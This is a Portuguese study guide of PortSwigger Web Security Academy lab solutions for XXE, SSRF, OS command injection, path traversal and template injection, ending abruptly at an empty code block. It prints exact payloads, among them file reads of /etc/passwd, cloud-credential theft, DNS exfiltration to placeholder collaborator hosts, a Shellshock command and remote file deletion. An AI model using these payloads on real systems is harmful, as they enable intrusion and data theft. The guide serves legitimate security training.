# Guia Completo de Injeções Web — PortSwigger Web Security Academy

> Cobertura técnica de XXE, SSRF, OS Command Injection, Path Traversal e SSTI.
> Payloads exatos, metodologia de cada lab, e tabelas de referência rápida.

---

## Sumário

1. [XXE — XML External Entity Injection](#1-xxe--xml-external-entity-injection)
2. [SSRF — Server-Side Request Forgery](#2-ssrf--server-side-request-forgery)
3. [OS Command Injection](#3-os-command-injection)
4. [Path Traversal](#4-path-traversal)
5. [SSTI — Server-Side Template Injection](#5-ssti--server-side-template-injection)
6. [Tabela de Payloads SSTI por Engine](#6-tabela-de-payloads-ssti-por-engine)

---

---

# 1. XXE — XML External Entity Injection

## Conceito

XXE é uma vulnerabilidade que explora o processamento de XML com suporte a entidades externas habilitado. O parser XML pode ser instruído a carregar recursos externos (arquivos locais, URLs internas) por meio de declarações `DOCTYPE`. A vulnerabilidade ocorre porque o padrão XML define entidades como mecanismo de reutilização de texto, e entidades *externas* permitem referenciar caminhos de arquivo ou URLs.

## Por que funciona

O parser resolve `&entidade;` antes de entregar o valor à aplicação. Se a entidade aponta para `file:///etc/passwd`, o parser lê o arquivo e substitui o marcador pelo conteúdo — que então vai parar na resposta HTTP.

## Tipos de XXE

| Tipo | Retorno visível | Técnica |
|------|----------------|---------|
| In-band | Sim | Entidade em campo refletido |
| SSRF via XXE | Sim (parcial) | Entidade aponta para URL interna |
| Blind OOB | Não | Exfiltração via DNS/HTTP para servidor externo |
| Blind via erro | Não direto | Erro do parser expõe dado no trace |
| XInclude | Sim | Quando o atacante controla só parte do XML |
| Via upload | Sim | SVG/DOCX processado pelo servidor |
| Via DTD local | Não | Reutiliza DTD já presente no servidor |

---

## Labs de XXE

### Lab 1 — Exploiting XXE using external entities to retrieve files (Apprentice)

**Objetivo:** Ler `/etc/passwd` via campo `productId` da requisição de verificação de estoque.

**Onde:** Interceptar requisição `POST /product/stock` com Burp Suite.

**Payload:**
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<stockCheck>
    <productId>&xxe;</productId>
    <storeId>1</storeId>
</stockCheck>
```

**Resultado esperado:** Conteúdo de `/etc/passwd` aparece na resposta, com linhas como `root:x:0:0:root:/root:/bin/bash`.

**Mecanismo:** O parser expande `&xxe;` lendo o arquivo local antes de entregar o valor à aplicação.

---

### Lab 2 — Exploiting XXE to perform SSRF attacks (Apprentice)

**Objetivo:** Usar XXE para acessar o serviço de metadados AWS (EC2 metadata endpoint) e recuperar credenciais IAM.

**Passo 1 — Descobrir o nome da role IAM:**
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/"> ]>
<stockCheck>
    <productId>&xxe;</productId>
    <storeId>1</storeId>
</stockCheck>
```
A resposta retorna o nome da role, por exemplo: `admin`

**Passo 2 — Obter as credenciais da role:**
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/admin"> ]>
<stockCheck>
    <productId>&xxe;</productId>
    <storeId>1</storeId>
</stockCheck>
```
A resposta retorna JSON com `AccessKeyId`, `SecretAccessKey` e `Token`.

**Mecanismo:** O servidor alvo faz uma requisição HTTP para o endpoint de metadados AWS como se fosse o próprio servidor EC2. O resultado é retornado ao atacante.

---

### Lab 3 — Blind XXE with out-of-band interaction (Practitioner)

**Objetivo:** Provar execução de SSRF cego causando uma requisição DNS/HTTP para servidor controlado (Burp Collaborator).

**Por que é "cego":** A resposta da aplicação não reflete o conteúdo da entidade. A confirmação vem dos logs do Collaborator.

**Payload:**
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://SEU-SUBDOMINIO.oastify.com"> ]>
<stockCheck>
    <productId>&xxe;</productId>
    <storeId>1</storeId>
</stockCheck>
```

**Como confirmar:** No painel do Burp Collaborator, verificar que chegou uma interação DNS e/ou HTTP com o subdomínio gerado.

**Nota:** Alguns parsers bloqueiam entidades externas regulares mas permitem entidades de parâmetro (ver Lab 4).

---

### Lab 4 — Blind XXE with out-of-band interaction via XML parameter entities (Practitioner)

**Objetivo:** Contornar restrições que bloqueiam entidades externas comuns usando entidades de parâmetro (`%`).

**Diferença técnica:** Entidades de parâmetro (`%nome`) só podem ser usadas dentro do DOCTYPE, não no corpo do XML. Alguns parsers bloqueiam entidades regulares mas aceitam entidades de parâmetro.

**Payload:**
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "http://SEU-SUBDOMINIO.oastify.com"> %xxe; ]>
<stockCheck>
    <productId>1</productId>
    <storeId>1</storeId>
</stockCheck>
```

**Como funciona:** `%xxe` é declarada como entidade de parâmetro e imediatamente usada com `%xxe;` dentro do próprio DOCTYPE, causando a requisição HTTP para o Collaborator.

---

### Lab 5 — Exploiting blind XXE to exfiltrate data using a malicious external DTD (Practitioner)

**Objetivo:** Exfiltrar o conteúdo de `/etc/hostname` via DNS para o Burp Collaborator.

**Arquitetura do ataque:**
1. Hospedar um DTD malicioso no exploit server do lab
2. Fazer a aplicação carregar esse DTD externo
3. O DTD encadeia entidades para exfiltrar o arquivo via requisição HTTP

**Arquivo malicioso.dtd** (hospedar em `https://SEU-EXPLOIT-SERVER/malicious.dtd`):
```xml
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfiltrate SYSTEM 'http://SEU-COLLABORATOR/?x=%file;'>">
%eval;
%exfiltrate;
```

**Payload na requisição:**
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "https://SEU-EXPLOIT-SERVER/malicious.dtd"> %xxe;]>
<stockCheck>
    <productId>1</productId>
    <storeId>1</storeId>
</stockCheck>
```

**Por que o `&#x25;` é necessário:** Dentro de uma declaração de entidade de parâmetro, o caractere `%` deve ser escapado como `&#x25;` para evitar conflito de parsing no DTD interno.

**Fluxo:**
1. `%xxe` carrega o DTD externo
2. `%eval` define `%exfiltrate` como entidade que faz requisição HTTP com o conteúdo de `%file`
3. O Collaborator recebe `/?x=CONTEUDO_DO_ARQUIVO`

---

### Lab 6 — Exploiting blind XXE to retrieve data via error messages (Practitioner)

**Objetivo:** Exfiltrar `/etc/passwd` via mensagem de erro do parser XML.

**Técnica:** Forçar o parser a tentar carregar um arquivo que não existe, usando o conteúdo do arquivo alvo como parte do caminho — o erro revela o dado.

**Arquivo malicioso.dtd:**
```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%error;
```

**Payload na requisição:**
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "https://SEU-EXPLOIT-SERVER/malicious.dtd"> %xxe;]>
<stockCheck>
    <productId>1</productId>
    <storeId>1</storeId>
</stockCheck>
```

**O que acontece:** O parser tenta abrir `file:///nonexistent/root:x:0:0:...` (o caminho contém o conteúdo do passwd). A mensagem de erro do parser inclui o caminho tentado — que contém os dados exfiltrados.

---

### Lab 7 — Exploiting XInclude to retrieve files (Practitioner)

**Objetivo:** Ler `/etc/passwd` em contexto onde o atacante não controla o DOCTYPE — apenas um campo dentro de um XML maior.

**Quando usar XInclude:** A aplicação embute dados do usuário dentro de um XML construído pelo servidor. O DOCTYPE está fora do alcance do atacante. XInclude é um padrão W3C que permite incluir documentos dentro de outros documentos XML.

**Payload** (injetado no parâmetro `productId` via POST ou GET):
```
<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo>
```

**Requisição completa:**
```
productId=<foo+xmlns:xi%3d"http://www.w3.org/2001/XInclude"><xi:include+parse%3d"text"+href%3d"file:///etc/passwd"/></foo>&storeId=1
```

**Detalhe técnico:** `parse="text"` é obrigatório; sem ele, o XInclude tenta parsear o arquivo como XML e falha no `/etc/passwd`.

---

### Lab 8 — Exploiting XXE via image file upload (Practitioner)

**Objetivo:** Ler `/etc/hostname` fazendo upload de um arquivo SVG malicioso na seção de comentários.

**Por que SVG:** SVG é baseado em XML. Se o servidor processa SVG para renderização (por exemplo, usando Batik/ImageMagick com suporte XML), ele executa entidades externas.

**Payload SVG** (salvar como `malicioso.svg`):
```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE ernw [ <!ENTITY xxe SYSTEM "file:///etc/hostname" > ]>
<svg width="128px" height="128px"
     xmlns="http://www.w3.org/2000/svg"
     xmlns:xlink="http://www.w3.org/1999/xlink"
     version="1.1">
  <text font-family="Verdana" font-size="16" x="10" y="40">&xxe;</text>
</svg>
```

**Passos:**
1. Fazer upload do SVG como avatar/imagem de comentário
2. Mudar o `Content-Type` para `image/svg+xml` se necessário
3. Visualizar a imagem gerada — o conteúdo de `/etc/hostname` aparece renderizado como texto no SVG

---

### Lab 9 — Exploiting XXE to retrieve data by repurposing a local DTD (Expert)

**Objetivo:** Explorar XXE quando a aplicação bloqueia DTDs externos, reutilizando um DTD já presente no servidor.

**O problema:** Filtros bloqueiam `SYSTEM "http://..."` e `SYSTEM "file://..."` em entidades de parâmetro externas. Porém, entidades de parâmetro internas (dentro do DOCTYPE) ainda funcionam para redefinir entidades de um DTD local.

**Técnica:** Encontrar um DTD no sistema que declare uma entidade de parâmetro customizável (como `%ISOamso;` no DTD do Yelp/GNOME), e redefinir essa entidade para executar o ataque.

**DTD local comum em sistemas Linux:** `/usr/share/yelp/dtd/docbookx.dtd` (declara `%ISOamso;`)

**Payload:**
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
    <!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">
    <!ENTITY % ISOamso '
        <!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
        <!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///nonexistent/&#x25;file;&#x27;>">
        &#x25;eval;
        &#x25;error;
    '>
    %local_dtd;
]>
<stockCheck>
    <productId>1</productId>
    <storeId>1</storeId>
</stockCheck>
```

**Fluxo de execução:**
1. `%local_dtd` carrega o DTD local do servidor
2. A redefinição de `%ISOamso` sobreescreve a entidade do DTD original
3. Quando o DTD é processado, `%ISOamso` executa a cadeia de exfiltração via erro

**Como encontrar DTDs locais:** Testar caminhos comuns como `/usr/share/xml/`, `/usr/share/sgml/`, `/etc/xml/`, ou verificar qual software está instalado.

---

## Resumo de Payloads XXE

| Lab | Técnica | Payload base |
|-----|---------|--------------|
| 1 | Entidade externa básica | `<!ENTITY xxe SYSTEM "file:///etc/passwd">` |
| 2 | SSRF via entidade | `<!ENTITY xxe SYSTEM "http://169.254.169.254/...">` |
| 3 | Blind OOB | `<!ENTITY xxe SYSTEM "http://collaborator.com">` |
| 4 | Entidade de parâmetro OOB | `<!ENTITY % xxe SYSTEM "http://collaborator.com"> %xxe;` |
| 5 | DTD externo + exfiltração | Encadeamento em DTD hospedado externamente |
| 6 | DTD externo + erro | Arquivo inexistente com dados no path |
| 7 | XInclude | `<xi:include parse="text" href="file:///etc/passwd"/>` |
| 8 | SVG upload | SVG com DOCTYPE malicioso |
| 9 | DTD local repurposado | Redefinição de entidade em DTD do sistema |

---

---

# 2. SSRF — Server-Side Request Forgery

## Conceito

SSRF permite que um atacante faça o servidor realizar requisições HTTP para destinos que normalmente seriam inacessíveis diretamente — como serviços internos, metadata endpoints de cloud, ou outros backends protegidos por firewall.

**Por que é grave:** O servidor executa a requisição com sua própria identidade e de dentro da rede interna, contornando firewalls, ACLs e autenticação baseada em IP.

## Superfícies de Ataque

- Parâmetros que recebem URLs (ex: `stockApi=http://...`, `url=`, `dest=`)
- Headers como `Referer`, `X-Forwarded-For`, `Host`
- Campos de URLs em corpos JSON/XML
- Funcionalidades de webhook, importação de URL, preview de link

---

## Labs de SSRF

### Lab 1 — Basic SSRF against the local server (Apprentice)

**Objetivo:** Acessar painel admin em `localhost/admin` e deletar o usuário `carlos`.

**Vetor:** Parâmetro `stockApi` na requisição de verificação de estoque.

**Passo 1 — Acessar o painel admin:**
```
stockApi=http://localhost/admin
```

**Passo 2 — Deletar o usuário:**
```
stockApi=http://localhost/admin/delete?username=carlos
```

**Por que funciona:** Muitas aplicações verificam a origem da requisição — quando vem de `localhost`, é tratada como confiável e sem autenticação. O atacante usa o servidor como proxy para si mesmo.

---

### Lab 2 — Basic SSRF against another back-end system (Apprentice)

**Objetivo:** Descobrir qual IP no range `192.168.0.0/24` tem um painel admin na porta 8080.

**Técnica:** Usar Burp Intruder para varrer os últimos octetos de 1 a 255.

**Payload no Intruder (posição marcada com §):**
```
stockApi=http://192.168.0.§1§:8080/admin
```

**Identificar o IP correto:** Resposta com status 200 e conteúdo de painel admin.

**Deletar o usuário (substituir IP encontrado):**
```
stockApi=http://192.168.0.182:8080/admin/delete?username=carlos
```

---

### Lab 3 — SSRF with blacklist-based input filter (Practitioner)

**Objetivo:** Contornar filtro que bloqueia `localhost`, `127.0.0.1` e `/admin`.

**Bypasses disponíveis para `localhost`:**
- `127.1` — forma abreviada válida
- `2130706433` — representação decimal de 127.0.0.1
- `017700000001` — representação octal
- `[::1]` — IPv6 loopback
- Domínio que resolve para 127.0.0.1

**Bypass para `/admin` (codificação URL dupla):**
- `%61%64%6d%69%6e` = `admin` em URL encoding simples (pode ser bloqueado)
- `%25%36%31%25%36%34%25%36%64%25%36%39%25%36%65` = double encoding

**Payload completo:**
```
stockApi=http://127.1/%25%36%31%25%36%34%25%36%64%25%36%39%25%36%65/delete?username=carlos
```

**Alternativa com maiúsculas:**
```
stockApi=http://127.1/ADMIN/delete?username=carlos
```

---

### Lab 4 — SSRF with whitelist-based input filter (Practitioner)

**Objetivo:** Contornar filtro que só aceita URLs do domínio `stock.weliketoshop.net`.

**Técnica:** Explorar como parsers de URL interpretam credenciais e fragmentos embutidos na URL.

**Bypass usando credenciais embutidas:**
```
http://localhost:80%2523@stock.weliketoshop.net/admin/delete?username=carlos
```

**Explicação do bypass:**
- `%2523` é `#` com double URL encoding (`%23` → `#`, `%2523` → `%23` que é decodificado para `#` na segunda passagem)
- O parser de validação vê `stock.weliketoshop.net` como host (passa no whitelist)
- Mas ao fazer a requisição, `localhost:80` é interpretado como o host e `#stock.weliketoshop.net/...` como fragmento (ignorado)
- Resultado: requisição vai para `localhost:80/admin/delete?username=carlos`

**Variação — fragmento para enganar o parser:**
```
https://expected-host.evil-host/path
https://evil-host#expected-host
```

---

### Lab 5 — SSRF with filter bypass via open redirection (Practitioner)

**Objetivo:** Usar uma vulnerabilidade de open redirect existente no site para contornar validação de URL.

**Por que funciona:** O filtro valida que a URL de `stockApi` é relativa ou está no domínio permitido. Um endpoint de redirecionamento aberto no mesmo domínio pode ser usado como proxy.

**Endpoint de redirect descoberto:**
```
GET /product/nextProduct?path=http://qualquer-url
```

**Payload final:**
```
stockApi=/product/nextProduct?path=http://192.168.0.12:8080/admin/delete?username=carlos
```

**Fluxo:**
1. A aplicação valida `/product/nextProduct?path=...` como URL relativa (válida)
2. O servidor faz GET para esse endpoint
3. O endpoint redireciona para `http://192.168.0.12:8080/admin/...`
4. O servidor segue o redirect — atingindo o backend interno

---

### Lab 6 — Blind SSRF with out-of-band detection (Practitioner)

**Objetivo:** Provar SSRF cego usando o header `Referer`, que o software de analytics do site processa.

**Vetor:** Header HTTP `Referer` — não é o parâmetro `stockApi`.

**Payload:**
```http
GET /product?productId=1 HTTP/1.1
Host: TARGET.web-security-academy.net
Referer: http://SEU-SUBDOMINIO.oastify.com
...
```

**Confirmação:** Verificar no Burp Collaborator que chegou interação DNS/HTTP do servidor alvo.

**Por que o Referer:** Muitos sistemas de analytics e logging processam o Referer para rastrear de onde os usuários vieram, fazendo requisições para validar ou registrar a URL.

---

### Lab 7 — Blind SSRF with Shellshock exploitation (Practitioner)

**Objetivo:** Usar SSRF cego para entregar um payload Shellshock a um servidor interno e exfiltrar o usuário do SO via DNS.

**Componentes do ataque:**
1. **Referer** aponta para o servidor interno (SSRF)
2. **User-Agent** carrega o payload Shellshock
3. **Burp Intruder** varre o range de IPs internos

**Payload Shellshock no User-Agent:**
```
() { :; }; /bin/bash -c "nslookup $(whoami).SEU-COLLABORATOR.oastify.com"
```

**Configuração do Intruder:**
```http
GET /product?productId=1 HTTP/1.1
Host: TARGET.web-security-academy.net
User-Agent: () { :; }; /bin/bash -c "nslookup $(whoami).SEU-COLLABORATOR.oastify.com"
Referer: http://192.168.0.§1§:8080/
```

- Posição de ataque: último octeto do IP no `Referer` (1 a 255)
- Quando o IP correto for atingido, o servidor Shellshock executa o payload
- O DNS do Collaborator recebe: `www-data.SEU-COLLABORATOR.oastify.com`

**O que é Shellshock (CVE-2014-6271):** Vulnerabilidade no bash onde funções definidas em variáveis de ambiente executam código arbitrário após o corpo da função. O `User-Agent` vira variável de ambiente via CGI/FastCGI.

---

## Resumo de Bypasses SSRF

| Filtro | Técnica de bypass |
|--------|------------------|
| Blacklist `localhost` | `127.1`, `2130706433`, `[::1]`, domínio → 127.0.0.1 |
| Blacklist `127.0.0.1` | `127.0.1`, octal `0177.0.0.01`, decimal `2130706433` |
| Blacklist `/admin` | Double URL encoding, maiúsculas `ADMIN` |
| Whitelist de domínio | Credenciais: `http://localhost@whitelist.com`, fragmento: `http://evil#whitelist.com` |
| Validação de URL relativa | Open redirect no mesmo domínio |
| Sem parâmetro visível | Headers: `Referer`, `X-Forwarded-For`, `X-Real-IP` |

---

---

# 3. OS Command Injection

## Conceito

OS Command Injection ocorre quando a aplicação passa dados controlados pelo usuário para funções que executam comandos de sistema operacional (como `system()`, `exec()`, `popen()` em PHP/Python, ou chamadas similares em outras linguagens) sem sanitização adequada.

**Impacto:** Comprometimento total do servidor — leitura de arquivos, execução de código arbitrário, pivoting para rede interna.

## Separadores de Comandos (Metacaracteres Shell)

| Caractere | Comportamento | Sistemas |
|-----------|--------------|---------|
| `\|` | Pipe — saída do 1º é entrada do 2º | Unix + Windows |
| `\|\|` | OR — executa 2º se 1º falhar | Unix + Windows |
| `&` | Background — executa ambos | Unix + Windows |
| `&&` | AND — executa 2º se 1º tiver sucesso | Unix + Windows |
| `;` | Separador simples — executa ambos | Unix |
| `\n` ou `0x0a` | Newline — novo comando | Unix |
| `` `cmd` `` | Substituição inline | Unix |
| `$(cmd)` | Substituição de comando | Unix |

## Comandos de Reconhecimento

| Propósito | Linux | Windows |
|-----------|-------|---------|
| Usuário atual | `whoami` | `whoami` |
| Informações do SO | `uname -a` | `ver` |
| Interfaces de rede | `ifconfig` | `ipconfig /all` |
| Conexões ativas | `netstat -an` | `netstat -an` |
| Processos rodando | `ps -ef` | `tasklist` |
| Listar diretório | `ls -la` | `dir` |
| Ler arquivo | `cat /etc/passwd` | `type C:\Windows\win.ini` |

---

## Labs de OS Command Injection

### Lab 1 — OS command injection, simple case (Apprentice)

**Objetivo:** Executar `whoami` via parâmetro `productId` ou `storeId`.

**Vetor:** Parâmetro `productId` em `POST /product/stock`.

**Payload:**
```
productId=1|whoami&storeId=1
```

**Alternativas:**
```
productId=1;whoami
productId=1 & whoami &
productId=$(whoami)
```

**Resultado:** A saída de `whoami` aparece diretamente na resposta HTTP.

---

### Lab 2 — Blind OS command injection with time delays (Practitioner)

**Objetivo:** Confirmar injeção cega causando delay de 10 segundos com `ping`.

**Vetor:** Parâmetro `email` no formulário de feedback.

**Payload:**
```
email=test@test.com|| ping -c 10 127.0.0.1 ||
```

**Como confirmar:** A resposta HTTP demora aproximadamente 10 segundos a mais do que o normal.

**Por que `ping -c 10`:** Envia 10 pacotes ICMP para localhost. Cada pacote leva ~1 segundo, totalizando 10s de delay.

**Variação Windows:**
```
email=test@test.com|| ping -n 10 127.0.0.1 ||
```

---

### Lab 3 — Blind OS command injection with output redirection (Practitioner)

**Objetivo:** Executar `whoami` e ver o resultado redirecionando output para um arquivo servido estaticamente.

**Vetor:** Parâmetro `email` no formulário de feedback.

**Passo 1 — Escrever o arquivo:**
```
email=test@test.com|| whoami > /var/www/images/output.txt ||
```

**Passo 2 — Ler o arquivo via parâmetro de imagem:**
```
GET /image?filename=output.txt
```

**Requisito:** O servidor deve ter um diretório com permissão de escrita acessível via web. `/var/www/images/` é um alvo comum em labs.

**Variação para outros dados:**
```
email=x|| cat /etc/passwd > /var/www/images/passwd.txt ||
```

---

### Lab 4 — Blind OS command injection with out-of-band interaction (Practitioner)

**Objetivo:** Provar execução de comandos via DNS sem output visível.

**Vetor:** Parâmetro `email`.

**Payload:**
```
email=test@test.com|| nslookup SEU-COLLABORATOR.oastify.com ||
```

**Variação com backtick:**
```
email=x||nslookup `whoami`.SEU-COLLABORATOR.oastify.com||
```

**Confirmação:** Verificar no Burp Collaborator a chegada de consulta DNS.

---

### Lab 5 — Blind OS command injection with out-of-band data exfiltration (Practitioner)

**Objetivo:** Exfiltrar o nome do usuário atual via subdomínio DNS.

**Vetor:** Parâmetro `email`.

**Payload:**
```
email=x||nslookup `whoami`.SEU-COLLABORATOR.oastify.com||
```

**Versão URL-encoded:**
```
email=x%7C%7Cnslookup+%60whoami%60.SEU-COLLABORATOR.oastify.com%7C%7C
```

**O que o Collaborator registra:** Uma consulta DNS para `www-data.SEU-COLLABORATOR.oastify.com` (onde `www-data` é o resultado de `whoami`).

**Variação para exfiltrar mais dados:**
```
email=x||nslookup $(cat /etc/hostname).SEU-COLLABORATOR.oastify.com||
```

---

## Resumo de Payloads OS Command Injection

| Lab | Técnica | Payload chave |
|-----|---------|--------------|
| 1 | In-band direto | `\| whoami` |
| 2 | Blind via delay | `\|\| ping -c 10 127.0.0.1 \|\|` |
| 3 | Blind via arquivo | `\|\| whoami > /var/www/images/out.txt \|\|` |
| 4 | Blind OOB DNS | `\|\| nslookup collaborator.com \|\|` |
| 5 | Blind OOB exfiltração | `` \|\| nslookup `whoami`.collaborator.com \|\| `` |

---

---

# 4. Path Traversal

## Conceito

Path Traversal (ou Directory Traversal) permite que um atacante acesse arquivos fora do diretório pretendido pela aplicação. Quando a aplicação constrói um caminho de arquivo usando input do usuário sem validação adequada, o atacante pode usar sequências `../` para subir na árvore de diretórios.

**Arquivo mais visado:** `/etc/passwd` (Linux) — confirma a vulnerabilidade. No Windows: `C:\Windows\win.ini` ou `C:\inetpub\wwwroot\web.config`.

## Como Identificar

- Parâmetros que recebem nomes de arquivo: `filename=`, `file=`, `img=`, `path=`, `page=`
- Requisições de imagens: `GET /image?filename=produto.jpg`
- Carregamento de templates ou recursos estáticos

---

## Labs de Path Traversal

### Lab 1 — File path traversal, simple case (Apprentice)

**Objetivo:** Ler `/etc/passwd` via parâmetro `filename` de imagem.

**Endpoint:** `GET /image?filename=`

**Payload:**
```
GET /image?filename=../../../etc/passwd
```

**Quantos `../` são necessários:** Depende de quantos níveis abaixo do filesystem a aplicação está. `../../../` sobe 3 níveis, suficiente da maioria dos web roots.

---

### Lab 2 — File path traversal, traversal sequences blocked with absolute path bypass (Apprentice)

**Objetivo:** Bypass de filtro que bloqueia sequências `../`.

**Técnica:** Usar caminho absoluto diretamente.

**Payload:**
```
GET /image?filename=/etc/passwd
```

**Por que funciona:** O filtro remove ou bloqueia `../`, mas não verifica se a entrada é um caminho absoluto começando com `/`.

---

### Lab 3 — File path traversal, traversal sequences stripped non-recursively (Practitioner)

**Objetivo:** Contornar filtro que remove `../` uma única vez (não de forma recursiva).

**Técnica:** Usar sequências aninhadas que, após uma passagem de remoção, resultam em `../`.

**Payloads:**
```
GET /image?filename=....//....//....//etc/passwd
```

**Lógica:** `....//` → após remover `../` de dentro → `../`

**Variações:**
```
....\/....\/....\/etc/passwd
..././..././..././etc/passwd
```

---

### Lab 4 — File path traversal, traversal sequences stripped with superfluous URL-decode (Practitioner)

**Objetivo:** Contornar filtro que decodifica URL e depois remove `../`.

**Técnica:** Double URL encoding — a aplicação decodifica o encoding externo, não reconhece `../` porque está ainda encoded internamente, passa o filtro, e depois decodifica novamente ao construir o caminho.

**Payload:**
```
GET /image?filename=..%252f..%252f..%252fetc/passwd
```

**Explicação:**
- `%252f` → `%2f` (após primeiro decode) → `/` (após segundo decode)
- O filtro vê `..%2f` que pode não reconhecer como traversal
- O filesystem recebe `../../../etc/passwd`

**Alternativas:**
```
%2e%2e%2f (../  em URL encoding simples)
%2e%2e/ (../ parcialmente encoded)
..%c0%af (encoding UTF-8 inválido de /)
..%ef%bc%8f (fullwidth solidus)
```

---

### Lab 5 — File path traversal, validation of start of path (Practitioner)

**Objetivo:** Contornar filtro que exige que o caminho comece com `/var/www/images`.

**Técnica:** Incluir o prefixo exigido mas escapar dele com `../`.

**Payload:**
```
GET /image?filename=/var/www/images/../../../etc/passwd
```

**Fluxo:**
- O filtro verifica: começa com `/var/www/images/` ✓
- O filesystem resolve: `/var/www/images/../../../` = `/etc/`
- Resultado: lê `/etc/passwd`

---

### Lab 6 — File path traversal, validation of file extension with null byte bypass (Practitioner)

**Objetivo:** Contornar filtro que exige extensão `.png` no final do filename.

**Técnica:** Null byte (`%00`) — termina a string antes da extensão em linguagens que usam strings C (PHP < 5.3.4, código C/C++ subjacente).

**Payload:**
```
GET /image?filename=../../../etc/passwd%00.png
```

**Por que funciona:** Em PHP antigo e código C, `%00` (NUL byte) termina a string. A validação vê `...passwd%00.png` (termina em `.png`), mas a função de abertura de arquivo vê apenas `...passwd`.

**Nota:** Não funciona em PHP >= 5.3.4 nem em linguagens modernas com strings gerenciadas.

---

## Resumo de Bypasses de Path Traversal

| Proteção | Bypass | Payload exemplo |
|----------|--------|----------------|
| Sem proteção | Traversal direto | `../../../etc/passwd` |
| Bloqueia `../` | Caminho absoluto | `/etc/passwd` |
| Remove `../` (não recursivo) | Sequências aninhadas | `....//....//....//etc/passwd` |
| URL decode antes de filtrar | Double URL encoding | `..%252f..%252f..%252fetc/passwd` |
| Exige prefixo de diretório | Prefixo + traversal | `/var/www/images/../../../etc/passwd` |
| Exige extensão específica | Null byte | `../../../etc/passwd%00.png` |

**Dica de automação:** O Burp Scanner detecta path traversal automaticamente. Para testes manuais, use a aba "Decoder" do Burp para gerar os encodings.

---

---

# 5. SSTI — Server-Side Template Injection

## Conceito

SSTI ocorre quando input do usuário é **concatenado diretamente** em um template, em vez de ser passado como dado/variável. O motor de template então processa o input como código de template, permitindo ao atacante executar expressões arbitrárias — potencialmente escalando para RCE.

**Diferença crítica:**
- **Seguro:** `template.render(username=user_input)` — input é dado
- **Vulnerável:** `template.render("Olá, " + user_input)` — input vira parte do template

## Metodologia de Detecção

### Passo 1 — Fuzz String Universal
```
${{<%[%'"}}%\
```
Erros indicam que a sintaxe de algum motor está sendo interpretada.

### Passo 2 — Testar Expressões Matemáticas

| Payload | Resultado esperado |
|---------|-------------------|
| `${7*7}` | `49` (Freemarker, Velocity, ERB) |
| `{{7*7}}` | `49` (Jinja2, Twig) |
| `<%= 7*7 %>` | `49` (ERB Ruby) |
| `#{7*7}` | `49` (Ruby/outros) |
| `{7*7}` | `49` (Smarty) |
| `{{7*'7'}}` | `49` em Twig, `7777777` em Jinja2 |

### Passo 3 — Árvore de Decisão por Sintaxe

```
Injetar {{7*7}}
├── Retorna 49 → Twig ou Jinja2
│   └── Injetar {{7*'7'}}
│       ├── Retorna 49 → Twig (PHP)
│       └── Retorna 7777777 → Jinja2 (Python)
├── Retorna erro → tentar ${7*7}
│   ├── Retorna 49 → Freemarker ou Velocity
│   └── Tentar <%= 7*7 %>
│       └── Retorna 49 → ERB (Ruby)
└── Sem resposta especial → tentar {7*7}
    └── Retorna 49 → Smarty (PHP)
```

---

## Labs de SSTI

### Lab 1 — Basic server-side template injection (Apprentice)

**Template Engine:** ERB (Ruby)
**Vetor:** Parâmetro `message` na URL, refletido na página.

**Detecção:**
```
?message=<%= 7*7 %>
```
Resposta retorna `49` — confirma ERB.

**Exploração — listar diretório:**
```
?message=<%= Dir.entries('/') %>
```

**Exploração — ler arquivo:**
```
?message=<%= File.read('/etc/passwd') %>
```

**Payload final — RCE para deletar arquivo:**
```
?message=<%= system('rm /home/carlos/morale.txt') %>
```

**Sintaxe ERB:** `<%= expressão %>` executa e imprime, `<% código %>` executa sem imprimir.

---

### Lab 2 — Basic server-side template injection (code context) (Practitioner)

**Template Engine:** Tornado (Python)
**Contexto:** O input não está em texto plano — está dentro de uma expressão de template existente como `{{user.name}}`.

**Como identificar o contexto:** O parâmetro `blog-post-author-display` aceita valores como `user.name`. A aplicação usa isso dentro de `{{...}}`.

**Passo 1 — Sair do contexto atual e confirmar SSTI:**
```
blog-post-author-display=user.name}}{{7*7
```
Se a página mostrar `49`, há injeção.

**Passo 2 — Confirmar Tornado:**
Tornado usa sintaxe `{% ... %}` para blocos de código Python.

**Payload final:**
```
blog-post-author-display=user.name}}{%25 import os %25}{{os.system('rm /home/carlos/morale.txt')
```

**Alternativa URL-encoded:**
```
blog-post-author-display=user.name%7D%7D%7B%25+import+os+%25%7D%7B%7Bos.system('rm+/home/carlos/morale.txt')
```

**Sintaxe Tornado:** Usa Python puro — `{% import os %}`, `{{ os.popen('cmd').read() }}`.

---

### Lab 3 — Server-side template injection using documentation (Practitioner)

**Template Engine:** Freemarker (Java)
**Como identificar:** Testar `${7*7}` → retorna `49`. Erro com `${debug}` revela "FreeMarker".

**Detecção:**
```
${7*7}
```

**Confirmação do engine:**
```
${badvar}
```
O erro menciona "FreeMarker" explicitamente no stack trace.

**Payload RCE:**
```
${"freemarker.template.utility.Execute"?new()("id")}
```

**Payload final para deletar arquivo:**
```
